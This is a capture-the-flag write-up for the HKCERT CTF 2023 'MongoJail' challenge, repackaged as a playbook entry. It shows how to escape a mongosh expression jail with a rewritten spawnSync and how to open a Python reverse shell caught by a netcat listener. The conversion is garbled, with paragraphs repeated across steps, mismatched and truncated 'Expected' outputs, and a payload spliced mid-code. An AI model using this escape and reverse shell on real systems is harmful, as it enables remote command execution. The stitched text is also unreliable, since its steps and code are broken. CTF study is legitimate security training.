---
id: challenge-mongojail-e08ebe
name: MongoJail
description: 49 solves / 250 points Author: ozetta Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: pwn
triggers: [mongojail, general, hkcert ctf 2023]
tools: [netcat, socat, python, file, docker]
artifacts: [.zip, .yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-8e0e3c22354d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# MongoJail

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-8e0e3c22354d.json` (`TECH-5021A06976C63EE0`)
**Source validation:** `imported`

## When to use

- MongoJail
- general
- HKCERT CTF 2023

## Steps

### 1. Background

Can you escape from Shibuya? Attachment: mongojail_29b79657d01916b2653c9388d76a53b9.zip Note: There is a guide for this challenge here.

```bash
nc chal.hkcert23.pwnable.hk 28225
```

### 2. Enumeration

In this challenge, we can Netcat into the challenge instance: Upon connecting, the server prompts me to enter a math expression. Let's try to enter 7*7: Yep. It respond 49. In this challenge, we can also download a file: In chall/Dockerfile, we can see how the challenge instance's Docker container built: First, it pulls the MongoDB version 7.0.2 Docker image, install Python 3 and socat. Then, copy chall.py and proof.sh to /home/ctfuser/. Finally, using socat to setup a TCP listener on port 1337,

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|20:43:29(HKT)]
└> nc chal.hkcert23.pwnable.hk 28225
Enter math expression:
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|21:20:56(HKT)] └> nodejs [...] > Object.keys(global).concat(module.constructor.builtinModules).concat(['require','module','globalThis']).filter((_)=>!/[@\\/-]/.test(_)).join(',') 'global,queueMicrotask,clearImmediate,setImmediate,structuredClone,clearInterval,clearTimeout,setInterval,setTimeout,atob,btoa,performance,fetch,_http_agent,_http_client,_http_common,_http_incoming,_http_outgoing,_http_server,_stream_duplex,_stream_pass

### 3. Enumeration (command 2)

In this challenge, we can Netcat into the challenge instance: Upon connecting, the server prompts me to enter a math expression. Let's try to enter 7*7: Yep. It respond 49. In this challenge, we can also download a file: In chall/Dockerfile, we can see how the challenge instance's Docker container built: First, it pulls the MongoDB version 7.0.2 Docker image, install Python 3 and socat. Then, copy chall.py and proof.sh to /home/ctfuser/. Finally, using socat to setup a TCP listener on port 1337,

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|20:43:29(HKT)]
└> nc chal.hkcert23.pwnable.hk 28225
Enter math expression:
7*7
49
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|21:20:56(HKT)] └> nodejs [...] > Object.keys(global).concat(module.constructor.builtinModules).concat(['require','module','globalThis']).filter((_)=>!/[@\\/-]/.test(_)).join(',') 'global,queueMicrotask,clearImmediate,setImmediate,structuredClone,clearInterval,clearTimeout,setInterval,setTimeout,atob,btoa,performance,fetch,_http_agent,_http_client,_http_common,_http_incoming,_http_outgoing,_http_server,_stream_duplex,_stream_pass

### 4. Enumeration (command 3)

In this challenge, we can Netcat into the challenge instance: Upon connecting, the server prompts me to enter a math expression. Let's try to enter 7*7: Yep. It respond 49. In this challenge, we can also download a file: In chall/Dockerfile, we can see how the challenge instance's Docker container built: First, it pulls the MongoDB version 7.0.2 Docker image, install Python 3 and socat. Then, copy chall.py and proof.sh to /home/ctfuser/. Finally, using socat to setup a TCP listener on port 1337,

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|20:45:47(HKT)]
└> file mongojail_29b79657d01916b2653c9388d76a53b9.zip
mongojail_29b79657d01916b2653c9388d76a53b9.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|20:45:49(HKT)]
└> unzip mongojail_29b79657d01916b2653c9388d76a53b9.zip
Archive:  mongojail_29b79657d01916b2653c9388d76a53b9.zip
   creating: chall/
 extracting: chall/proof.sh
  inflating: chall/Dockerfile
  inflating: chall/chall.py
  inflating: docker-compose.yml
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|21:20:56(HKT)] └> nodejs [...] > Object.keys(global).concat(module.constructor.builtinModules).concat(['require','module','globalThis']).filter((_)=>!/[@\\/-]/.test(_)).join(',') 'global,queueMicrotask,clearImmediate,setImmediate,structuredClone,clearInterval,clearTimeout,setInterval,setTimeout,atob,btoa,performance,fetch,_http_agent,_http_client,_http_common,_http_incoming,_http_outgoing,_http_server,_stream_duplex,_stream_pass

### 5. Exploitation

With that said, we can use the this keyword to get the global object: Then, in the global object, we can get the process object, which is the current process (mongosh) object: Next, in the process object, there's a binding function: Which allows us to find a module like fs: In the blog post that we've mentioned, we can execute system commands without require by using the rewrote version of spawnSync function in child_process module from https://gist.github.com/CapacitorSet/c41ab55a54437dcbcb4e62

```bash
spawn_sync = this.process.binding('spawn_sync'); normalizeSpawnArguments = function(c,b,a){if(Array.isArray(b)?b=b.slice(0):(a=b,b=[]),a===undefined&&(a={}),a=Object.assign({},a),a.shell){const g=[c].concat(b).join(' ');typeof a.shell==='string'?c=a.shell:c='/bin/sh',b=['-c',g];}typeof a.argv0==='string'?b.unshift(a.argv0):b.unshift(c);var d=a.env||this.process.env;var e=[];for(var f in d)e.push(f+'='+d[f]);return{file:c,args:b,options:a,envPairs:e};};spawnSync = function(){var d=normalizeSpawnArguments.apply(null,arguments);var a=d.options;var c;if(a.file=d.file,a.args=d.args,a.envPairs=d.envPairs,a.stdio=[{type:'pipe',readable:!0,writable:!1},{type:'pipe',readable:!1,writable:!0},{type:'pipe',readable:!1,writable:!0}],a.input){var g=a.stdio[0]=util._extend({},a.stdio[0]);g.input=a.input;}for(c=0;c<a.stdio.length;c++){var e=a.stdio[c]&&a.stdio[c].input;if(e!=null){var f=a.stdio[c]=util._extend({},a.stdio[c]);isUint8Array(e)?f.input=e:f.input=Buffer.from(e,a.encoding);}};var b=spawn_sync.spawn(a);if(b.output&&a.encoding&&a.encoding!=='buffer')for(c=0;c<b.output.length;c++){if(!b.output[c])continue;b.output[c]=b.output[c].toString(a.encoding);}return b.stdout=b.output&&b.output[1],b.stderr=b.output&&b.output[2],b.error&&(b.error= b.error + 'spawnSync '+d.file,b.error.path=d.file,b.error.spawnargs=d.args.slice(1)),b;}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|22:04:56(HKT)] └> nc chal.hkcert23.pwnable.hk 28225 Enter math expression: this { global: { global: [Circular *1], clearImmediate: [Function: clearImmediate], setImmediate: [Function: setImmediate] { [Symbol(nodejs.util.promisify.custom)]: [Getter] }, clearInterval: [Function: clearInterval], [...] ... ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|22:09:57(HKT)] └> nc chal.hkcert23.pwnable.hk 28225 Enter ma

### 6. Exploitation (command 2)

With that said, we can use the this keyword to get the global object: Then, in the global object, we can get the process object, which is the current process (mongosh) object: Next, in the process object, there's a binding function: Which allows us to find a module like fs: In the blog post that we've mentioned, we can execute system commands without require by using the rewrote version of spawnSync function in child_process module from https://gist.github.com/CapacitorSet/c41ab55a54437dcbcb4e62

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.11|13:53:30(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|22:04:56(HKT)] └> nc chal.hkcert23.pwnable.hk 28225 Enter math expression: this { global: { global: [Circular *1], clearImmediate: [Function: clearImmediate], setImmediate: [Function: setImmediate] { [Symbol(nodejs.util.promisify.custom)]: [Getter] }, clearInterval: [Function: clearInterval], [...] ... ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|22:09:57(HKT)] └> nc chal.hkcert23.pwnable.hk 28225 Enter ma

### 7. Exploitation (command 3)

With that said, we can use the this keyword to get the global object: Then, in the global object, we can get the process object, which is the current process (mongosh) object: Next, in the process object, there's a binding function: Which allows us to find a module like fs: In the blog post that we've mentioned, we can execute system commands without require by using the rewrote version of spawnSync function in child_process module from https://gist.github.com/CapacitorSet/c41ab55a54437dcbcb4e62

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.11|13:53:43(HKT)]
└> nc chal.hkcert23.pwnable.hk 28225
Enter math expression:
spawn_sync = this.process.binding('spawn_sync'); normalizeSpawnArguments = function(c,b,a){if(Array.isArray(b)?b=b.slice(0):(a=b,b=[]),a===undefined&&(a={}),a=Object.assign({},a),a.shell){const g=[c].concat(b).join(' ');typeof a.shell==='string'?c=a.shell:c='/bin/sh',b=['-c',g];}typeof a.argv0==='string'?b.unshift(a.argv0):b.unshift(c);var d=a.env||this.process.env;var e=[];for(var f in d)e.push(f+'='+d[f]);return{file:c,args:b,options:a,envPairs:e};};spawnSync = function(){var d=normalizeSpawnArguments.apply(null,arguments);var a=d.options;var c;if(a.file=d.file,a.args=d.args,a.envPairs=d.envPairs,a.stdio=[{type:'pipe',readable:!0,writable:!1},{type:'pipe',readable:!1,writable:!0},{type:'pipe',readable:!1,writable:!0}],a.input){var g=a.stdio[0]=util._extend({},a.stdio[0]);g.input=a.input;}for(c=0;c",));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);']);
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|22:04:56(HKT)] └> nc chal.hkcert23.pwnable.hk 28225 Enter math expression: this { global: { global: [Circular *1], clearImmediate: [Function: clearImmediate], setImmediate: [Function: setImmediate] { [Symbol(nodejs.util.promisify.custom)]: [Getter] }, clearInterval: [Function: clearInterval], [...] ... ┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2023/pwn/MongoJail)-[2023.11.12|22:09:57(HKT)] └> nc chal.hkcert23.pwnable.hk 28225 Enter ma

## Placeholders to review

`HKCERT`, `HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
